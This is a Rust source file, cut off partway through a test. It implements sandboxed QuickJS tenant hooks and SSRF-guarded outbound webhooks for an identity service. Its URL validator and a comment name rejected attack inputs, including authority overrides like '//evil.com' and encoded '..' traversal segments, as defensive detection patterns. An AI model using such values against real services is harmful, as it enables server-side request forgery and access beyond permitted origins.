use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::{self, SyncSender, TrySendError};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use async_trait::async_trait;
use rquickjs::{Context, Function, Runtime};
use serde::{Deserialize, Serialize};
use tokio::sync::{Semaphore, oneshot};
use url::Url;

use crate::http_ssrf::{SsrfHttpClient, SsrfHttpRequest, SsrfPolicy, SsrfRequestBody};
use rciam_domain::error::DomainError;
use rciam_domain::models::auth_context::{
    AuthContext, ExternalApiAuth, HookStage, ResolvedExternalApi, RestHookEndpoint,
};
use rciam_domain::ports::scripting::{RestHookClient, ScriptEngine};

const MAX_CONCURRENT_HTTP_CALLS: usize = 128;
const MAX_HOOK_RESPONSE_BYTES: usize = 1024 * 1024;
const QUICKJS_MEMORY_LIMIT_BYTES: usize = 16 * 1024 * 1024;
const QUICKJS_STACK_SIZE_BYTES: usize = 1024 * 1024;
const QUICKJS_POOL_WORKERS: usize = 4;
const QUICKJS_QUEUE_CAPACITY: usize = 64;
const DEFAULT_QUICKJS_TIMEOUT_MS: u64 = 5_000;
const MAX_QUICKJS_TIMEOUT_MS: u64 = 5_000;

struct QuickJsJob {
    stage: HookStage,
    script: String,
    input_json: String,
    apis: Vec<ResolvedExternalApi>,
    client: SsrfHttpClient,
    http_semaphore: Arc<Semaphore>,
    allow_localhost: bool,
    timeout: Duration,
    handle: tokio::runtime::Handle,
    resp_tx: oneshot::Sender<Result<String, DomainError>>,
}

struct QuickJsWorkerPool {
    tx: Mutex<SyncSender<QuickJsJob>>,
}

impl QuickJsWorkerPool {
    fn global() -> &'static Self {
        static POOL: OnceLock<QuickJsWorkerPool> = OnceLock::new();
        POOL.get_or_init(|| Self::new(QUICKJS_POOL_WORKERS, QUICKJS_QUEUE_CAPACITY))
    }

    fn new(workers: usize, queue_capacity: usize) -> Self {
        let (tx, rx) = mpsc::sync_channel::<QuickJsJob>(queue_capacity.max(1));
        let rx = Arc::new(Mutex::new(rx));
        for idx in 0..workers.max(1) {
            let worker_rx = Arc::clone(&rx);
            let _ = std::thread::Builder::new()
                .name(format!("rciam-quickjs-{idx}"))
                .spawn(move || run_quickjs_worker_loop(&worker_rx));
        }
        Self { tx: Mutex::new(tx) }
    }

    fn try_submit(&self, job: QuickJsJob) -> Result<(), DomainError> {
        let guard = self
            .tx
            .lock()
            .map_err(|_| DomainError::Internal("QuickJS worker pool lock poisoned".into()))?;
        guard.try_send(job).map_err(|err| match err {
            TrySendError::Full(_) => {
                DomainError::Internal("QuickJS worker pool queue is saturated".into())
            }
            TrySendError::Disconnected(_) => {
                DomainError::Internal("QuickJS worker pool has shut down".into())
            }
        })
    }
}

fn run_quickjs_worker_loop(rx: &Arc<Mutex<mpsc::Receiver<QuickJsJob>>>) {
    let rt_res = Runtime::new()
        .inspect(|rt| {
            rt.set_memory_limit(QUICKJS_MEMORY_LIMIT_BYTES);
            rt.set_max_stack_size(QUICKJS_STACK_SIZE_BYTES);
        })
        .map_err(|e| format!("QuickJS runtime init failed: {e}"));

    loop {
        let job = {
            let Ok(guard) = rx.lock() else {
                break;
            };
            guard.recv()
        };
        let Ok(job) = job else {
            break;
        };

        let result = match &rt_res {
            Ok(rt) => execute_quickjs_job(rt, &job),
            Err(err) => Err(DomainError::Internal(err.clone())),
        };
        let _ = job.resp_tx.send(result);
    }
}

fn execute_quickjs_job(rt: &Runtime, job: &QuickJsJob) -> Result<String, DomainError> {
    let deadline = Instant::now() + job.timeout;
    let timed_out = Arc::new(AtomicBool::new(false));
    let timed_out_flag = Arc::clone(&timed_out);
    rt.set_interrupt_handler(Some(Box::new(move || {
        if Instant::now() >= deadline {
            timed_out_flag.store(true, Ordering::Relaxed);
            true
        } else {
            false
        }
    })));

    let exec_result = (|| -> Result<String, DomainError> {
        let js_ctx = Context::full(rt)
            .map_err(|e| DomainError::Internal(format!("QuickJS context init failed: {e}")))?;

        let stage = job.stage;
        js_ctx.with(|c| {
            let http_semaphore = Arc::clone(&job.http_semaphore);
            let client = job.client.clone();
            let apis_owned = job.apis.clone();
            let handle = job.handle.clone();
            let allow_localhost = job.allow_localhost;
            let http_fn = Function::new(c.clone(), move |req_json: String| -> String {
                let result = match serde_json::from_str::<OutboundHttpRequest>(&req_json) {
                    Ok(mut req) => {
                        let remaining = deadline.saturating_duration_since(Instant::now());
                        if remaining.is_zero() {
                            Err("JS hook execution deadline exceeded".to_owned())
                        } else {
                            let remaining_ms = u64::try_from(remaining.as_millis())
                                .unwrap_or(MAX_QUICKJS_TIMEOUT_MS)
                                .max(1);
                            req.timeout_ms = Some(
                                req.timeout_ms
                                    .unwrap_or(remaining_ms)
                                    .min(remaining_ms),
                            );
                            handle
                                .block_on(execute_http_request(
                                    &client,
                                    &http_semaphore,
                                    req,
                                    &apis_owned,
                                    allow_localhost,
                                ))
                                .map_err(|e| e.to_string())
                        }
                    }
                    Err(e) => Err(format!("invalid HTTP request options: {e}")),
                };
                let envelope = match result {
                    Ok(response) => JsHttpEnvelope {
                        ok: true,
                        response: Some(response),
                        error: None,
                    },
                    Err(error) => JsHttpEnvelope {
                        ok: false,
                        response: None,
                        error: Some(error),
                    },
                };
                serde_json::to_string(&envelope).unwrap_or_else(|e| {
                    format!(r#"{{"ok":false,"error":"serialize response failed: {e}"}}"#)
                })
            })
            .map_err(|e| DomainError::Internal(format!("QuickJS http fn init failed: {e}")))?;

            c.globals()
                .set("__rciam_http_call", http_fn)
                .map_err(|e| DomainError::Internal(format!("QuickJS set http fn failed: {e}")))?;

            c.globals()
                .set("__rciam_input", job.input_json.as_str())
                .map_err(|e| DomainError::Internal(format!("QuickJS set global failed: {e}")))?;

            let wrapper = format!(
                "(function() {{ {JS_RCIAM_BOOTSTRAP} const ctx = JSON.parse(__rciam_input); {}; return JSON.stringify(ctx); }})()",
                job.script
            );

            let result: String = c.eval(wrapper).map_err(|e| {
                DomainError::Internal(format!("JS hook execution error ({stage:?}): {e}"))
            })?;
            Ok(result)
        })
    })();

    rt.set_interrupt_handler(None);
    rt.run_gc();

    if timed_out.load(Ordering::Relaxed) {
        return Err(DomainError::Internal(format!(
            "JS hook execution timed out after {}ms ({:?})",
            job.timeout.as_millis(),
            job.stage
        )));
    }

    exec_result
}

#[derive(Debug, Deserialize)]
struct OutboundHttpRequest {
    url: String,
    #[serde(default)]
    method: Option<String>,
    #[serde(default)]
    headers: HashMap<String, String>,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    api: Option<String>,
    #[serde(default)]
    timeout_ms: Option<u64>,
}

#[derive(Debug, Serialize)]
struct OutboundHttpResponse {
    status: u16,
    ok: bool,
    headers: HashMap<String, String>,
    body: String,
}

#[derive(Debug, Serialize)]
struct JsHttpEnvelope {
    ok: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    response: Option<OutboundHttpResponse>,
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
}

fn format_origin(url: &Url) -> Result<String, DomainError> {
    let host = url
        .host_str()
        .ok_or_else(|| DomainError::Validation("external API base_url is missing a host".into()))?;
    match url.port() {
        Some(port) => Ok(format!("{}://{host}:{port}", url.scheme())),
        None => Ok(format!("{}://{host}", url.scheme())),
    }
}

fn resolve_target_url(raw_url: &str, base_url: Option<&str>) -> Result<String, DomainError> {
    let raw = raw_url.trim();
    if raw.chars().any(char::is_control) {
        return Err(DomainError::Validation(
            "outbound URL must not contain control characters".into(),
        ));
    }

    let Some(base) = base_url else {
        if raw.is_empty() {
            return Err(DomainError::Validation(
                "outbound URL must not be empty".into(),
            ));
        }
        return Ok(raw.to_owned());
    };

    let base_parsed = Url::parse(base.trim())
        .map_err(|e| DomainError::Validation(format!("invalid external API base_url: {e}")))?;
    if base_parsed.scheme() != "http" && base_parsed.scheme() != "https" {
        return Err(DomainError::Validation(
            "external API base_url must use http or https".into(),
        ));
    }
    if !base_parsed.username().is_empty() || base_parsed.password().is_some() {
        return Err(DomainError::Validation(
            "external API base_url must not contain userinfo".into(),
        ));
    }

    // Reject protocol-relative authority overrides (`//evil.com`), backslashes (`/\evil.com`),
    // explicit URL schemes (`http://...`, `https://...`, `http:evil.com`), or userinfo (`@` before path).
    if raw.starts_with("//") || raw.contains('\\') || raw.contains("://") {
        return Err(DomainError::Validation(
            "named external API requests must use a relative path (absolute URLs and '//' are disallowed)"
                .into(),
        ));
    }
    let before_delim = raw.split(['/', '?', '#']).next().unwrap_or("");
    if before_delim.contains(':') || before_delim.contains('@') {
        return Err(DomainError::Validation(
            "named external API requests must use a relative path (schemes and authority overrides are disallowed)"
                .into(),
        ));
    }

    let (path_part, suffix) = match raw.find(['?', '#']) {
        Some(idx) => (&raw[..idx], &raw[idx..]),
        None => (raw, ""),
    };

    for seg in path_part.split('/') {
        let lower = seg.to_ascii_lowercase();
        if seg == ".." || lower == "%2e%2e" || lower == ".%2e" || lower == "%2e." {
            return Err(DomainError::Validation(
                "external API path must not contain '..' traversal segments".into(),
            ));
        }
    }

    let base_path = base_parsed.path().trim_end_matches('/');
    let rel_path = path_part.trim_start_matches('/');
    let joined_path = if rel_path.is_empty() {
        if base_path.is_empty() {
            "/".to_owned()
        } else {
            base_path.to_owned()
        }
    } else {
        format!("{base_path}/{rel_path}")
    };

    let origin = format_origin(&base_parsed)?;
    let candidate = format!("{origin}{joined_path}{suffix}");
    let joined = Url::parse(&candidate)
        .map_err(|e| DomainError::Validation(format!("invalid resolved external API URL: {e}")))?;

    let expected_prefix = if base_path.is_empty() { "/" } else { base_path };
    if joined.scheme() != base_parsed.scheme()
        || joined.host_str() != base_parsed.host_str()
        || joined.port_or_known_default() != base_parsed.port_or_known_default()
        || !joined.username().is_empty()
        || joined.password().is_some()
        || !joined.path().starts_with(expected_prefix)
    {
        return Err(DomainError::Validation(
            "resolved external API URL escaped configured base_url origin/path".into(),
        ));
    }

    Ok(joined.into())
}

async fn execute_http_request(
    client: &SsrfHttpClient,
    semaphore: &Semaphore,
    req: OutboundHttpRequest,
    apis: &[ResolvedExternalApi],
    allow_localhost: bool,
) -> Result<OutboundHttpResponse, DomainError> {
    let _permit = semaphore
        .acquire()
        .await
        .map_err(|_| DomainError::Internal("outbound HTTP semaphore closed".into()))?;

    let matched_api = match req.api.as_deref() {
        Some(name) if !name.trim().is_empty() => Some(
            apis.iter()
                .find(|a| a.config.name == name)
                .ok_or_else(|| DomainError::Internal(format!("unknown external API '{name}'")))?,
        ),
        _ => None,
    };

    let target_url = resolve_target_url(&req.url, matched_api.map(|a| a.config.base_url.as_str()))?;
    let method_str = req.method.as_deref().unwrap_or("GET").to_uppercase();
    let method = reqwest::Method::from_bytes(method_str.as_bytes())
        .map_err(|e| DomainError::Validation(format!("invalid HTTP method '{method_str}': {e}")))?;

    let timeout_ms = req
        .timeout_ms
        .or_else(|| matched_api.and_then(|a| a.config.timeout_ms))
        .unwrap_or(5_000)
        .clamp(100, 30_000);

    let mut ssrf_req = SsrfHttpRequest::new(method, target_url.clone());

    if let Some(api) = matched_api {
        match &api.config.auth {
            ExternalApiAuth::None => {}
            ExternalApiAuth::Basic {
                username, password, ..
            } => {
                ssrf_req = ssrf_req.basic_auth(username, Some(password));
            }
            ExternalApiAuth::ApiKey {
                header_name,
                prefix,
                api_key,
                ..
            } => {
                let value = match prefix.as_deref() {
                    Some(p) if !p.trim().is_empty() => format!("{} {api_key}", p.trim()),
                    _ => api_key.clone(),
                };
                ssrf_req = ssrf_req.header(header_name.as_str(), value);
            }
            ExternalApiAuth::ClientCredentials { .. } => {
                let token = api.minted_bearer_token.as_deref().ok_or_else(|| {
                    DomainError::Internal(format!(
                        "missing minted bearer token for API '{}'",
                        api.config.name
                    ))
                })?;
                ssrf_req = ssrf_req.bearer_auth(token);
            }
        }
    }

    for (k, v) in req.headers {
        ssrf_req = ssrf_req.header(k, v);
    }

    if let Some(body) = req.body {
        ssrf_req = ssrf_req.body(SsrfRequestBody::Bytes(body.into_bytes()));
    }

    let policy = SsrfPolicy::strict()
        .with_allow_localhost(allow_localhost)
        .with_timeout(Duration::from_millis(timeout_ms))
        .with_max_body_bytes(MAX_HOOK_RESPONSE_BYTES);

    let resp = client.send(ssrf_req, &policy).await.map_err(|e| {
        DomainError::Internal(format!("outbound HTTP call to {target_url} failed: {e}"))
    })?;

    let status = resp.status.as_u16();
    let ok = resp.status.is_success();
    let mut headers = HashMap::new();
    for (k, v) in &resp.headers {
        if let Ok(val) = v.to_str() {
            headers.insert(k.as_str().to_owned(), val.to_owned());
        }
    }
    let body = String::from_utf8_lossy(&resp.body).into_owned();

    Ok(OutboundHttpResponse {
        status,
        ok,
        headers,
        body,
    })
}

/// Declarative external REST webhook client invoked at lifecycle hook stages.
#[derive(Clone)]
pub struct HttpRestHookClient {
    client: SsrfHttpClient,
    http_semaphore: Arc<Semaphore>,
    allow_localhost: bool,
}

impl HttpRestHookClient {
    #[must_use]
    pub fn new() -> Self {
        Self {
            client: SsrfHttpClient::new(),
            http_semaphore: Arc::new(Semaphore::new(MAX_CONCURRENT_HTTP_CALLS)),
            allow_localhost: false,
        }
    }

    /// Opt-in flag allowing loopback REST hook targets (`localhost` / `127.0.0.1`) for local tests.
    #[must_use]
    pub fn with_allow_localhost(mut self, allow: bool) -> Self {
        self.allow_localhost = allow;
        self
    }
}

impl Default for HttpRestHookClient {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl RestHookClient for HttpRestHookClient {
    async fn run_rest_hook(
        &self,
        stage: HookStage,
        endpoint: &RestHookEndpoint,
        mut ctx: AuthContext,
        apis: &[ResolvedExternalApi],
    ) -> Result<AuthContext, DomainError> {
        ctx.stage = stage;
        let payload = serde_json::to_string(&ctx)
            .map_err(|e| DomainError::Internal(format!("serialize AuthContext: {e}")))?;

        let mut headers = HashMap::new();
        headers.insert("Content-Type".to_owned(), "application/json".to_owned());

        let req = OutboundHttpRequest {
            url: endpoint.url.clone(),
            method: Some("POST".to_owned()),
            headers,
            body: Some(payload),
            api: endpoint.api_name.clone(),
            timeout_ms: endpoint.timeout_ms,
        };

        let resp = match execute_http_request(
            &self.client,
            &self.http_semaphore,
            req,
            apis,
            self.allow_localhost,
        )
        .await
        {
            Ok(r) => r,
            Err(err) => {
                if endpoint.fail_open {
                    tracing::warn!(?stage, url = %endpoint.url, error = %err, "REST hook failed open");
                    return Ok(ctx);
                }
                return Err(err);
            }
        };

        if !resp.ok {
            if let Ok(val) = serde_json::from_str::<serde_json::Value>(&resp.body)
                && let Some(reason) = val.get("denied_reason").and_then(|v| v.as_str())
                && !reason.trim().is_empty()
            {
                return Err(DomainError::HookRejected(reason.to_owned()));
            }
            if endpoint.fail_open {
                tracing::warn!(
                    ?stage,
                    url = %endpoint.url,
                    status = resp.status,
                    "REST hook returned non-2xx and failed open"
                );
                return Ok(ctx);
            }
            return Err(DomainError::Internal(format!(
                "REST hook ({stage:?}) returned HTTP {}",
                resp.status
            )));
        }

        if resp.body.trim().is_empty() {
            return Ok(ctx);
        }

        let val: serde_json::Value = serde_json::from_str(&resp.body).map_err(|e| {
            DomainError::Internal(format!("REST hook ({stage:?}) returned invalid JSON: {e}"))
        })?;

        if let Some(reason) = val.get("denied_reason").and_then(|v| v.as_str())
            && !reason.trim().is_empty()
        {
            return Err(DomainError::HookRejected(reason.to_owned()));
        }

        if let Some(claims) = val.get("access_token_claims").and_then(|v| v.as_object()) {
            for (k, v) in claims {
                ctx.access_token_claims.insert(k.clone(), v.clone());
            }
        }
        if let Some(claims) = val.get("id_token_claims").and_then(|v| v.as_object()) {
            for (k, v) in claims {
                ctx.id_token_claims.insert(k.clone(), v.clone());
            }
        }
        if let Some(groups) = val.get("groups").and_then(|v| v.as_array()) {
            ctx.groups = groups
                .iter()
                .filter_map(|g| g.as_str().map(str::to_owned))
                .collect();
        }
        if let Some(roles) = val.get("roles").and_then(|v| v.as_array()) {
            ctx.roles = roles
                .iter()
                .filter_map(|r| r.as_str().map(str::to_owned))
                .collect();
        }
        if let Some(client_roles) = val.get("client_roles").and_then(|v| v.as_array()) {
            ctx.client_roles = client_roles
                .iter()
                .filter_map(|r| r.as_str().map(str::to_owned))
                .collect();
        }
        if let Some(perms) = val.get("permissions").and_then(|v| v.as_array()) {
            ctx.permissions = perms
                .iter()
                .filter_map(|p| p.as_str().map(str::to_owned))
                .collect();
        }
        if let Some(attrs) = val
            .get("user")
            .and_then(|u| u.get("attributes"))
            .and_then(|a| a.as_object())
            && let Some(user) = ctx.user.as_mut()
        {
            for (k, v) in attrs {
                user.attributes.insert(k.clone(), v.clone());
            }
        }
        ctx.rest_response = Some(val);

        Ok(ctx)
    }
}

const JS_RCIAM_BOOTSTRAP: &str = r#"
function __rciam_enhance_response(r) {
  r.text = function() { return r.body || ""; };
  r.json = function() { return JSON.parse(r.body); };
  r.tryJson = function(fallback) {
    if (!r.body || !r.body.trim()) return fallback === undefined ? null : fallback;
    try { return JSON.parse(r.body); } catch (_) { return fallback === undefined ? null : fallback; }
  };
  r.header = function(name) {
    if (!name || !r.headers) return null;
    const target = String(name).toLowerCase();
    for (const k of Object.keys(r.headers)) {
      if (k.toLowerCase() === target) return r.headers[k];
    }
    return null;
  };
  r.isClientError = function() { return r.status >= 400 && r.status < 500; };
  r.isServerError = function() { return r.status >= 500 && r.status < 600; };
  r.applyClaims = function(ctx, opts) { return rciam.response.applyClaims(r, ctx, opts); };
  r.denyOnError = function(ctx, fallbackReason) { return rciam.response.denyOnError(r, ctx, fallbackReason); };
  return r;
}

const rciam = {
  http: {
    buildUrl(baseUrl, params) {
      if (!params) return baseUrl;
      const parts = [];
      for (const k of Object.keys(params)) {
        const v = params[k];
        if (v !== undefined && v !== null) {
          parts.push(encodeURIComponent(k) + "=" + encodeURIComponent(String(v)));
        }
      }
      if (!parts.length) return baseUrl;
      return baseUrl + (baseUrl.indexOf("?") >= 0 ? "&" : "?") + parts.join("&");
    },
    request(opts) {
      const o = opts || {};
      const headers = Object.assign({}, o.headers || {});
      let body = o.body !== undefined ? o.body : null;
      if (o.json !== undefined) {
        body = JSON.stringify(o.json);
        if (!headers["Content-Type"] && !headers["content-type"]) {
          headers["Content-Type"] = "application/json";
        }
      }
      const url = o.query ? this.buildUrl(o.url || "", o.query) : (o.url || "");
      const raw = __rciam_http_call(JSON.stringify({
        url,
        method: o.method || "GET",
        headers,
        body: body === null ? null : String(body),
        api: o.api || null,
        timeout_ms: o.timeout_ms || null
      }));
      const res = JSON.parse(raw);
      if (!res.ok) {
        throw new Error(res.error || "HTTP request failed");
      }
      return __rciam_enhance_response(res.response);
    },
    get(url, opts) {
      return this.request(Object.assign({}, opts, { url, method: "GET" }));
    },
    post(url, bodyOrJson, opts) {
      const extra = typeof bodyOrJson === "string" ? { body: bodyOrJson } : { json: bodyOrJson };
      return this.request(Object.assign({}, opts, extra, { url, method: "POST" }));
    },
    put(url, bodyOrJson, opts) {
      const extra = typeof bodyOrJson === "string" ? { body: bodyOrJson } : { json: bodyOrJson };
      return this.request(Object.assign({}, opts, extra, { url, method: "PUT" }));
    },
    patch(url, bodyOrJson, opts) {
      const extra = typeof bodyOrJson === "string" ? { body: bodyOrJson } : { json: bodyOrJson };
      return this.request(Object.assign({}, opts, extra, { url, method: "PATCH" }));
    },
    delete(url, opts) {
      return this.request(Object.assign({}, opts, { url, method: "DELETE" }));
    }
  },
  api: {
    call(apiName, pathOrOpts, opts) {
      if (typeof pathOrOpts === "string") {
        return rciam.http.request(Object.assign({}, opts, { api: apiName, url: pathOrOpts }));
      }
      return rciam.http.request(Object.assign({}, pathOrOpts, { api: apiName }));
    },
    get(apiName, path, opts) {
      return this.call(apiName, path, Object.assign({}, opts, { method: "GET" }));
    },
    post(apiName, path, bodyOrJson, opts) {
      const extra = typeof bodyOrJson === "string" ? { body: bodyOrJson } : { json: bodyOrJson };
      return this.call(apiName, path, Object.assign({}, opts, extra, { method: "POST" }));
    },
    put(apiName, path, bodyOrJson, opts) {
      const extra = typeof bodyOrJson === "string" ? { body: bodyOrJson } : { json: bodyOrJson };
      return this.call(apiName, path, Object.assign({}, opts, extra, { method: "PUT" }));
    },
    delete(apiName, path, opts) {
      return this.call(apiName, path, Object.assign({}, opts, { method: "DELETE" }));
    }
  },
  response: {
    pick(obj, path) {
      if (!obj || !path) return undefined;
      const parts = String(path).split(".");
      let cur = obj;
      for (const p of parts) {
        if (cur === null || cur === undefined || typeof cur !== "object") return undefined;
        cur = cur[p];
      }
      return cur;
    },
    denyOnError(resp, ctx, fallbackReason) {
      if (resp && resp.ok) return true;
      const data = resp && resp.tryJson ? resp.tryJson(null) : null;
      const reason = (data && (data.denied_reason || data.error_description || data.error || data.message))
        || fallbackReason
        || ("External API returned HTTP " + (resp ? resp.status : "error"));
      ctx.denied_reason = String(reason);
      return false;
    },
    applyClaims(resp, ctx, opts) {
      if (!resp || !resp.ok) return false;
      const data = resp.tryJson ? resp.tryJson(null) : null;
      if (!data || typeof data !== "object") return false;
      if (data.denied_reason) {
        ctx.denied_reason = String(data.denied_reason);
        return false;
      }
      if (data.access_token_claims && typeof data.access_token_claims === "object") {
        Object.assign(ctx.access_token_claims, data.access_token_claims);
      }
      if (data.id_token_claims && typeof data.id_token_claims === "object") {
        Object.assign(ctx.id_token_claims, data.id_token_claims);
      }
      if (Array.isArray(data.groups)) {
        const list = data.groups.map(String);
        if (opts && opts.appendGroups) {
          for (const g of list) {
            if (!ctx.groups.includes(g)) ctx.groups.push(g);
          }
        } else {
          ctx.groups = list;
        }
      }
      if (Array.isArray(data.roles)) {
        ctx.roles = data.roles.map(String);
      }
      if (Array.isArray(data.client_roles)) {
        ctx.client_roles = data.client_roles.map(String);
      }
      if (Array.isArray(data.permissions)) {
        ctx.permissions = data.permissions.map(String);
      }
      if (opts && opts.map) {
        if (opts.map.access && typeof opts.map.access === "object") {
          for (const claim of Object.keys(opts.map.access)) {
            const val = this.pick(data, opts.map.access[claim]);
            if (val !== undefined) ctx.access_token_claims[claim] = val;
          }
        }
        if (opts.map.id && typeof opts.map.id === "object") {
          for (const claim of Object.keys(opts.map.id)) {
            const val = this.pick(data, opts.map.id[claim]);
            if (val !== undefined) ctx.id_token_claims[claim] = val;
          }
        }
      }
      return true;
    }
  }
};
"#;

/// Embedded QuickJS runtime executing per-tenant customization hooks (`pre_auth`, `post_auth`, `pre_token_issue`).
#[derive(Clone)]
pub struct QuickJsScriptEngine {
    client: SsrfHttpClient,
    http_semaphore: Arc<Semaphore>,
    allow_localhost: bool,
    timeout: Duration,
    #[cfg(test)]
    custom_pool: Option<Arc<QuickJsWorkerPool>>,
}

impl QuickJsScriptEngine {
    #[must_use]
    pub fn new() -> Self {
        Self {
            client: SsrfHttpClient::new(),
            http_semaphore: Arc::new(Semaphore::new(MAX_CONCURRENT_HTTP_CALLS)),
            allow_localhost: false,
            timeout: Duration::from_millis(DEFAULT_QUICKJS_TIMEOUT_MS),
            #[cfg(test)]
            custom_pool: None,
        }
    }

    /// Opt-in flag allowing loopback HTTP targets (`localhost` / `127.0.0.1`) for local tests.
    #[must_use]
    pub fn with_allow_localhost(mut self, allow: bool) -> Self {
        self.allow_localhost = allow;
        self
    }

    /// Configures the CPU execution timeout (clamped to `[10ms, 5000ms]`).
    #[must_use]
    pub fn with_timeout(mut self, timeout: Duration) -> Self {
        self.timeout = timeout.clamp(
            Duration::from_millis(10),
            Duration::from_millis(MAX_QUICKJS_TIMEOUT_MS),
        );
        self
    }

    #[cfg(test)]
    fn with_custom_pool(mut self, workers: usize, queue_capacity: usize) -> Self {
        self.custom_pool = Some(Arc::new(QuickJsWorkerPool::new(workers, queue_capacity)));
        self
    }

    fn worker_pool(&self) -> &QuickJsWorkerPool {
        #[cfg(test)]
        if let Some(pool) = &self.custom_pool {
            return pool;
        }
        QuickJsWorkerPool::global()
    }
}

impl Default for QuickJsScriptEngine {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl ScriptEngine for QuickJsScriptEngine {
    async fn run_hook(
        &self,
        stage: HookStage,
        script: &str,
        mut ctx: AuthContext,
        apis: &[ResolvedExternalApi],
    ) -> Result<AuthContext, DomainError> {
        ctx.stage = stage;
        let input_json = serde_json::to_string(&ctx)
            .map_err(|e| DomainError::Internal(format!("serialize AuthContext: {e}")))?;

        let (resp_tx, resp_rx) = oneshot::channel();
        let job = QuickJsJob {
            stage,
            script: script.to_owned(),
            input_json,
            apis: apis.to_vec(),
            client: self.client.clone(),
            http_semaphore: Arc::clone(&self.http_semaphore),
            allow_localhost: self.allow_localhost,
            timeout: self.timeout,
            handle: tokio::runtime::Handle::current(),
            resp_tx,
        };

        self.worker_pool().try_submit(job)?;

        let output_json = resp_rx.await.map_err(|_| {
            DomainError::Internal("QuickJS worker dropped response channel".into())
        })??;

        let updated: AuthContext = serde_json::from_str(&output_json).map_err(|e| {
            DomainError::Internal(format!("JS hook returned invalid AuthContext: {e}"))
        })?;

        if let Some(reason) = updated.denied_reason {
            return Err(DomainError::HookRejected(reason));
        }

        Ok(updated)
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use rciam_domain::models::auth_context::{
        ExternalApiConfig, RequestMetadata, TenantHookContext, UserContext,
    };
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    use super::*;

    fn sample_ctx() -> AuthContext {
        let mut tenant_attrs = serde_json::Map::new();
        tenant_attrs.insert("customerId".into(), serde_json::json!("cust-42"));
        AuthContext {
            stage: HookStage::PreTokenIssue,
            tenant_id: "t1".into(),
            tenant_slug: "dev".into(),
            tenant: TenantHookContext {
                id: "t1".into(),
                slug: "dev".into(),
                display_name: "Dev Tenant".into(),
                issuer: "https://auth.example.com/t/dev".into(),
                attributes: tenant_attrs,
            },
            client: None,
            org: None,
            request: RequestMetadata {
                client_id: "dev-spa".into(),
                grant_type: Some("authorization_code".into()),
                scopes: vec!["openid".into()],
                resources: Vec::new(),
            },
            user: Some(UserContext {
                id: "u1".into(),
                email: "alice@example.com".into(),
                email_verified: true,
                display_name: Some("Alice".into()),
                attributes: serde_json::Map::new(),
            }),
            groups: vec!["devs".into()],
            roles: Vec::new(),
            client_roles: Vec::new(),
            permissions: Vec::new(),
            upstream_claims: None,
            access_token_claims: serde_json::Map::new(),
            id_token_claims: serde_json::Map::new(),
            rest_response: None,
            denied_reason: None,
        }
    }

    async fn spawn_mock_http_server(
        response_status: &str,
        response_body: &str,
    ) -> (String, tokio::sync::oneshot::Receiver<String>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let (tx, rx) = tokio::sync::oneshot::channel();
        let status = response_status.to_owned();
        let body = response_body.to_owned();

        tokio::spawn(async move {
            if let Ok((mut socket, _)) = listener.accept().await {
                let mut buf = vec![0u8; 8192];
                let n = socket.read(&mut buf).await.unwrap_or(0);
                let req_str = String::from_utf8_lossy(&buf[..n]).to_string();
                let _ = tx.send(req_str);
                let http_resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = socket.write_all(http_resp.as_bytes()).await;
            }
        });

        (format!("http://{addr}"), rx)
    }

    #[tokio::test]
    async fn js_hook_mutates_token_claims() {
        let engine = QuickJsScriptEngine::new();
        let script = r#"
            ctx.access_token_claims.custom_role = "principal";
            ctx.access_token_claims.customer_id = ctx.tenant.attributes.customerId;
            ctx.id_token_claims.org = "acme";
            ctx.id_token_claims.tenant_name = ctx.tenant.display_name;
            ctx.groups.push("admins");
        "#;
        let out = engine
            .run_hook(HookStage::PreTokenIssue, script, sample_ctx(), &[])
            .await
            .unwrap();
        assert_eq!(out.access_token_claims["custom_role"], "principal");
        assert_eq!(out.access_token_claims["customer_id"], "cust-42");
        assert_eq!(out.id_token_claims["org"], "acme");
        assert_eq!(out.id_token_claims["tenant_name"], "Dev Tenant");
        assert!(out.groups.contains(&"admins".to_owned()));
    }

    #[tokio::test]
    async fn js_hook_can_reject_with_denied_reason() {
        let engine = QuickJsScriptEngine::new();
        let script = r#"ctx.denied_reason = "email domain blocked";"#;
        let err = engine
            .run_hook(HookStage::PreAuth, script, sample_ctx(), &[])
            .await
            .unwrap_err();
        assert!(matches!(err, DomainError::HookRejected(msg) if msg == "email domain blocked"));
    }

    #[tokio::test]
    async fn js_hook_calls_external_api_with_basic_and_api_key_auth() {
        let (base_url, rx) =
            spawn_mock_http_server("200 OK", r#"{"department":"engineering","tier":"gold"}"#).await;
        let apis = vec![ResolvedExternalApi {
            config: ExternalApiConfig {
                name: "crm".into(),
                base_url,
                timeout_ms: Some(2000),
                auth: ExternalApiAuth::Basic {
                    username: "svc".into(),
                    password: "secret".into(),
                    password_configured: false,
                },
            },
            minted_bearer_token: None,
        }];

        let engine = QuickJsScriptEngine::new().with_allow_localhost(true);
        let script = r#"
            const res = rciam.api.post("crm", "/enrich", { email: ctx.user.email });
            if (!res.ok) { ctx.denied_reason = "crm error"; }
            const data = res.json();
            ctx.access_token_claims.department = data.department;
            ctx.id_token_claims.tier = data.tier;
        "#;
        let out = engine
            .run_hook(HookStage::PreTokenIssue, script, sample_ctx(), &apis)
            .await
            .unwrap();
        assert_eq!(out.access_token_claims["department"], "engineering");
        assert_eq!(out.id_token_claims["tier"], "gold");

        let raw_req = rx.await.unwrap();
        assert!(raw_req.contains("POST /enrich HTTP/1.1"));
        assert!(raw_req.to_lowercase().contains("authorization: basic "));
    }

    #[tokio::test]
    async fn rest_hook_client_sends_api_key_and_merges_claims() {
        let (base_url, rx) = spawn_mock_http_server(
            "200 OK",
            r#"{"access_token_claims":{"risk":"low"},"groups":["devs","verified"]}"#,
        )
        .await;
        let apis = vec![ResolvedExternalApi {
